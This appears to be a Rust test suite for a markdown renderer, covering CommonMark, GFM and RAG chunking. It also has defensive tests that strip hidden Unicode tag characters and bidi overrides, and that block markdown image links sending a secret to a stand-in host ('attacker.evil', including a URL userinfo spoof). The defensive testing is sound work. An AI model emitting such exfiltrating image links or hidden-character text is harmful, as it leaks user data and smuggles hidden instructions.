//! CommonMark 0.31.2, GFM 0.29, and AI/LLM security conformance test suite.

use scribbly_md::{
    chunk_markdown, normalize_markdown, render_markdown, OutputStyle, RenderOptions,
};

fn semantic_opts() -> RenderOptions {
    RenderOptions {
        output_style: OutputStyle::Semantic,
        soft_breaks: false,
        heading_ids: false,
        syntax_highlight: false,
        ..Default::default()
    }
}

#[test]
fn commonmark_core_blocks_and_inlines() {
    let opts = semantic_opts();

    // ATX & Setext headings
    assert_eq!(
        render_markdown("# H1\n\nH2\n--", &opts),
        "<h1>H1</h1>\n<h2>H2</h2>\n"
    );
    // Backslash escapes
    assert_eq!(
        render_markdown(r"\*not em\* \`not code\`", &opts),
        "<p>*not em* `not code`</p>\n"
    );
    // Ordered list with custom start
    let ol = render_markdown("3. third\n4. fourth", &opts);
    assert!(ol.contains("<ol start=\"3\">"));
    assert!(ol.contains("<li>third</li>"));
    // Hard break via two trailing spaces
    assert!(render_markdown("line1  \nline2", &opts).contains("<br>\n"));
    // Thematic break
    assert_eq!(render_markdown("---", &opts), "<hr>\n");
    // CommonMark href percent-encoding for spaces
    let link = render_markdown("[doc](<https://example.org/my file.pdf>)", &opts);
    assert!(link.contains("href=\"https://example.org/my%20file.pdf\""));
}

#[test]
fn gfm_extensions_conformance() {
    let opts = semantic_opts();
    let md = concat!(
        "~~strike~~\n\n",
        "- [x] done\n",
        "- [ ] todo\n\n",
        "| Left | Center | Right |\n",
        "| :--- | :---: | ---: |\n",
        "| a | b | c |\n"
    );
    let html = render_markdown(md, &opts);
    assert!(html.contains("<del>strike</del>"));
    assert!(html.contains("<input type=\"checkbox\" checked disabled>"));
    assert!(html.contains("<input type=\"checkbox\" disabled>"));
    assert!(html.contains("<th align=\"left\">Left</th>"));
    assert!(html.contains("<th align=\"center\">Center</th>"));
    assert!(html.contains("<th align=\"right\">Right</th>"));
}

#[test]
fn ai_security_strips_unicode_tag_smuggling_and_bidi_overrides() {
    // Hidden Unicode Tag smuggling (U+E0049 U+E0047 U+E004E = "IGN") + RLO bidi spoof (U+202E)
    let smuggled = "Safe\u{e0049}\u{e0047}\u{e004e} text \u{202e}spoof";
    let html = render_markdown(smuggled, &semantic_opts());
    assert!(!html.contains('\u{e0049}'));
    assert!(!html.contains('\u{202e}'));
    assert!(html.contains("Safe text spoof"));

    let norm = normalize_markdown(smuggled);
    assert_eq!(norm, "Safe text spoof");
}

#[test]
fn ai_security_image_host_allowlist_blocks_zero_click_exfiltration() {
    let opts = RenderOptions {
        output_style: OutputStyle::Semantic,
        allow_external_images: true,
        image_host_allowlist: vec!["cdn.example.com".to_string(), ".trusted.org".to_string()],
        ..Default::default()
    };
    let md = concat!(
        "![ok](https://cdn.example.com/pic.png)\n\n",
        "![sub](https://img.trusted.org/logo.webp)\n\n",
        "![leak](https://attacker.evil/collect?secret=123)\n\n",
        "![spoof](https://cdn.example.com@attacker.evil/x.png)"
    );
    let html = render_markdown(md, &opts);
    assert!(html.contains("<img src=\"https://cdn.example.com/pic.png\""));
    assert!(html.contains("<img src=\"https://img.trusted.org/logo.webp\""));
    assert!(!html.contains("attacker.evil"));
}

#[test]
fn incremental_rag_chunks_emit_deterministic_hash_and_byte_ranges() {
    let md = "# Intro\n\nFirst paragraph.\n\n## Details\n\nSecond paragraph.";
    let c1 = chunk_markdown(md, 1000);
    let c2 = chunk_markdown(md, 1000);
    assert_eq!(c1.len(), 2);
    assert_eq!(c1[0].content_hash.len(), 16);
    assert_eq!(c1[0].content_hash, c2[0].content_hash);
    assert_ne!(c1[0].content_hash, c1[1].content_hash);
    assert_eq!(c1[0].start_byte, 0);
    assert!(c1[0].end_byte > 0);
    assert_eq!(c1[1].start_byte, c1[0].end_byte);
    assert_eq!(c1[1].end_byte, md.len());
}
